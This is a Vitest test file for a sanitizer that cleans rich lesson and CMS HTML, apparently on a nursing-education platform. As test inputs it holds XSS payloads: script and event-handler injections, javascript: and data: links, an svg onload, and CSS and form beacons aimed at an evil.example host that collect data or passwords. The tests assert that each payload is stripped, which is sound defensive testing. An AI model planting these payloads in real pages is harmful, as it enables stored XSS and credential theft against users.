/**
 * sanitizeLessonHtml (lib/sanitize.ts) — real XSS vectors must be stripped
 * while legitimate lesson/CMS rich content survives.
 *
 * The sanitizer is the single gate for Tiptap HTML on lesson create/update
 * AND for CMS page bodies, and the lesson page re-sanitizes at render time
 * — so a bypass here is stored XSS for every learner. These tests pin the
 * allowlist behaviour: if a vector below ever survives, the test fails
 * loudly instead of silently shipping the hole.
 */
import { describe, expect, it } from "vitest";
import { sanitizeLessonHtml } from "../lib/sanitize";

describe("sanitizeLessonHtml", () => {
  it("strips <script> tags but keeps the surrounding text", () => {
    const out = sanitizeLessonHtml(
      '<script>alert("xss")</script><p>Lesson text</p>',
    );
    expect(out).not.toContain("<script");
    expect(out).not.toContain("alert");
    expect(out).toContain("<p>Lesson text</p>");
  });

  it("strips inline event handlers (onerror / onclick / onload)", () => {
    const out = sanitizeLessonHtml(
      '<p onclick="steal()">click me</p><img src="https://example.com/x.png" onerror="alert(1)" alt="x" />',
    );
    expect(out).not.toContain("onclick");
    expect(out).not.toContain("onerror");
    expect(out).not.toContain("steal()");
    expect(out).not.toContain("alert(1)");
    // The elements themselves survive, handler-free.
    expect(out).toContain("<p>click me</p>");
    expect(out).toContain('src="https://example.com/x.png"');
  });

  it("strips javascript: hrefs (and other non-allowlisted schemes)", () => {
    const out = sanitizeLessonHtml(
      '<a href="javascript:alert(1)">evil</a><a href="data:text/html,<script>alert(1)</script>">evil 2</a>',
    );
    expect(out).not.toContain("javascript:");
    expect(out).not.toContain("data:text/html");
    expect(out).not.toContain("alert(1)");
    expect(out).toContain("evil");
  });

  it("discards <iframe> and <svg> entirely (not in the allowlist)", () => {
    const out = sanitizeLessonHtml(
      '<iframe src="https://evil.example/phish"></iframe><svg onload="alert(1)"><circle r="5" /></svg><p>safe</p>',
    );
    expect(out).not.toContain("<iframe");
    expect(out).not.toContain("<svg");
    expect(out).not.toContain("evil.example");
    expect(out).not.toContain("alert(1)");
    expect(out).toContain("<p>safe</p>");
  });

  it("strips style attributes and <style> blocks (style-based exfiltration)", () => {
    const out = sanitizeLessonHtml(
      '<style>p { background: url(https://evil.example/log?x=1); }</style><p style="background:url(https://evil.example/log)">text</p>',
    );
    expect(out).not.toContain("<style");
    expect(out).not.toContain("style=");
    expect(out).not.toContain("evil.example");
    expect(out).toContain("<p>text</p>");
  });

  it("strips form / input / button elements (no interactive HTML in lessons)", () => {
    const out = sanitizeLessonHtml(
      '<form action="https://evil.example/steal"><input name="password" /><button>Submit</button></form><p>done</p>',
    );
    expect(out).not.toContain("<form");
    expect(out).not.toContain("<input");
    expect(out).not.toContain("<button");
    expect(out).not.toContain("evil.example");
    expect(out).toContain("<p>done</p>");
  });

  it("keeps legitimate headings, lists, links, tables and formatting", () => {
    const out = sanitizeLessonHtml(
      '<h2>التمريض المتقدم</h2><p>Read <strong>this</strong> and <em>that</em>.</p>' +
        '<ul><li>One</li><li>Two</li></ul>' +
        '<blockquote>Note</blockquote>' +
        '<a href="https://example.com/guide">guide</a>' +
        '<table><thead><tr><th>Dose</th></tr></thead><tbody><tr><td>5 mg</td></tr></tbody></table>',
    );
    expect(out).toContain("<h2>التمريض المتقدم</h2>");
    expect(out).toContain("<strong>this</strong>");
    expect(out).toContain("<em>that</em>");
    expect(out).toContain("<ul><li>One</li><li>Two</li></ul>");
    expect(out).toContain("<blockquote>Note</blockquote>");
    expect(out).toContain('href="https://example.com/guide"');
    expect(out).toContain("<th>Dose</th>");
    expect(out).toContain("<td>5 mg</td>");
  });

  it("forces safe link attributes (target=_blank + rel=noopener noreferrer)", () => {
    const out = sanitizeLessonHtml(
      '<a href="https://example.com">link</a>',
    );
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it("allows http/https/mailto links but not img data: URIs", () => {
    const out = sanitizeLessonHtml(
      '<a href="mailto:nurse@example.com">mail</a><img src="data:image/png;base64,AAAA" alt="x" />',
    );
    expect(out).toContain('href="mailto:nurse@example.com"');
    expect(out).not.toContain("data:image/png");
  });

  it("returns an empty string for empty input", () => {
    expect(sanitizeLessonHtml("")).toBe("");
  });
});
